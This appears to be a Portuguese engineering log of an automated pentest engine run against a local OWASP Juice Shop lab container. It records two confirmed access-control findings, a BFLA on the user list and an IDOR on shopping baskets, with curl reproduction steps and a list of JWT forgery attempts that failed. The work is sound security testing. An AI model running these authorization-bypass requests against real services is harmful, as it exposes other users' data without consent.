# F2 num alvo real — OWASP Juice Shop (29/11/2026)

O F2 estava provado no laboratório (`engine/tests/lab2.py`, duas contas, uma falha por
classe). Faltava o que o plano chama de critério inteiro: **uma app que não é nossa**.
Este documento regista a corrida, o que foi provado, e o que a app real obrigou a mudar.

## Alvo

**OWASP Juice Shop 20.5.0** (imagem `bkimminich/juice-shop:latest`), em Docker no `tisme`,
publicado em `127.0.0.1:3005` (a porta 3000 do `tisme` já estava ocupada pelo `boca-livre`).

```bash
ssh tisme@tisme-mcp 'docker run -d --name profanus-juice -p 127.0.0.1:3005:3000 bkimminich/juice-shop:latest'
```

A app arranca em ~60 s (o `docker logs` diz `Server listening on port 3000`). O motor corre
**no próprio `tisme`**, contra `127.0.0.1` — nenhum pedido sai para a rede.

## Contas

Três, todas reais na app (nenhum mock):

| conta | papel | como entrou | `id` no intake |
|---|---|---|---|
| `alice@profanus.test` | customer | `POST /api/Users` (registo público) | 6 (id do **carrinho**) |
| `bruno@profanus.test` | customer | `POST /api/Users` | 7 |
| `admin@juice-sh.op` | admin | conta semeada pelo Juice Shop (`admin123`) | 1 |

As passwords vivem em `docs/accounts.juiceshop.json` (instância de teste, descartável);
a evidência do run é redigida pelo motor. Os ids e os `UserId` são **desta** base de
dados: recriar as contas muda-os (ver "Repetir", no fim).

## O que o Juice Shop obrigou a mudar no intake

Nada de novo no motor, três coisas no JSON:

1. **O token vem em JSON aninhado**: o login (`POST /rest/user/login`) devolve
   `{"authentication":{"token":"…"}}` → `capture: "json:authentication.token"`.
   O corpo do login é JSON, não `application/x-www-form-urlencoded`.
2. **`GET /rest/user/whoami` devolve `{"user":{}}`** — vazio. Serve para saber que a sessão
   vale, não para marcar a conta. O marcador passou a ser o `UserId` no **próprio carrinho**:
   `GET /rest/basket/{id}` com a regex `"UserId":26[^0-9]`. É o que o IDOR tem de provar:
   que o `UserId` que volta não é o de quem pediu.
3. **O `id` da conta é o id do carrinho**, não o do utilizador (alice → user 26, carrinho 6).
   O IDOR é sobre o carrinho, por isso é o carrinho que a conta declara.

Uma correcção no motor veio daqui: `access.redact` só conhecia `password=…` em query
string, e o Juice Shop manda `{"password":"…"}` em JSON — a password ficava na evidência.
Passou a redigir as duas formas (`PW_JSON`).

## A corrida

```bash
cd /tmp/f2-engine/PTAAS/engine          # git archive 61c6aa2 PTAAS/engine
python3 -m profanus run --asset domain=127.0.0.1:3005 --remote tisme --run-minutes 8 \
  --accounts /tmp/f2-engine/accounts.juiceshop.json --stages e3b,e4,e5 --out /tmp/juice
```

`--stages e3b,e4,e5`: o E0/E1 não interessam aqui (a superfície é declarada no intake); o
que se mede é o E3b (as dez classes de acesso), o E4 (os portões, que reexecutam cada
testemunho) e o E5 (o relatório).

## O que foi provado

**F-01 · BFLA · high** — `GET /api/Users` devolve a lista inteira de utilizadores a uma
conta `customer`. O anónimo leva 401.

- testemunho: `GET /api/Users` com o Bearer de `bruno` → 200 e contém `admin@juice-sh.op`
- controlo: o mesmo pedido **sem** sessão → 401, sem o marcador (0/2)
- verdict do E4: `testemunho 2/2 e controlo 0/2`

**F-02 · IDOR/BOLA · high** — `GET /rest/basket/{id}` devolve o carrinho de outra conta.
Três instâncias numa só corrida (o relatório agrupa-as): o carrinho da `alice` (6) lido
pelo `bruno`, o do `bruno` (7) lido pela `alice`, e o do **admin** (1) lido pela `alice`.

```json
GET /rest/basket/6  (Bearer do bruno)  ->  200
{"status":"success","data":{"id":6,"coupon":null,"UserId":26,"createdAt":"2026-11-29T13:31:13.658Z","Products":[]}}
```

- testemunho: o pedido acima contém `"UserId":26,` (o dono do carrinho 6)
- controlo: a mesma conta no próprio carrinho (`/rest/basket/7`) → contém `"UserId":27,` e
  **não** o da vítima (0/2)
- verdict do E4: `testemunho 2/2 e controlo 0/2`

Reproduzir à mão (o token é de uma conta `customer`; a password está no intake):

```bash
TOKEN=$(curl -s -X POST http://127.0.0.1:3005/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"bruno@profanus.test","password":"<password do intake>"}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["authentication"]["token"])')
curl -sS http://127.0.0.1:3005/rest/basket/6 -H "Authorization: Bearer $TOKEN"
```

## Cobertura honesta (do `stage-e3b.json`)

| classe | resultado |
|---|---|
| idor | 4 candidatos (3 instâncias) — **provado** |
| bfla | 1 achado — **provado** |
| bypass403 | correu, sem mordida: `/api/Users` responde 200 a um customer (é a própria BFLA), não há 403 a furar |
| jwt | correu, sem mordida: RS256 com chave forte; `alg=none`, HMAC fraco e assinatura não verificada foram todos recusados |
| csrf | não testado: `surface.post` vazio no intake |
| graphql | não testado: `surface.graphql` vazio (o Juice Shop tem `/graphql`, não foi declarado) |
| massassign | não testado: `surface.post[].fields` vazio |
| reset | não testado: `surface.reset` vazio (`/rest/user/reset-password` existe) |
| ratelimit | não testado: `surface.login` vazio (o login é JSON; as sondas de login mandam form) |
| enum | não testado: idem |

As quatro últimas linhas são trabalho de intake, não de motor: a superfície não foi
declarada nesta corrida. O E4 promoveu **2 de 5** candidatos; os outros 3 são instâncias
do mesmo IDOR.

## Evidência

- `tisme:~/profanus/evidence/juice-F2-20261129/` — `run.json`, `stage-e3b.json`,
  `stage-e4.json`, `report.{md,json,sarif}`, `evidence.json` e `ev/` (as respostas cruas,
  com `sha256` no manifesto).
- `/tmp/juice/` no `tisme`, enquanto o diretório durar.

## Repetir do zero

```bash
# 1) subir a app
ssh tisme@tisme-mcp 'docker start profanus-juice'      # ou o docker run acima
# 2) registar as contas e ler os ids (muda a cada base nova)
#    POST /api/Users  -> data.id (utilizador) e, no login, authentication.bid (carrinho)
# 3) ajustar accounts.juiceshop.json: "id" = bid, regex do marcador = "UserId":<user id>
# 4) correr o comando da secção "A corrida"
```

No fim do trabalho o container foi **parado** (não fica a consumir RAM no `tisme`):

```bash
ssh tisme@tisme-mcp 'docker stop profanus-juice'
```
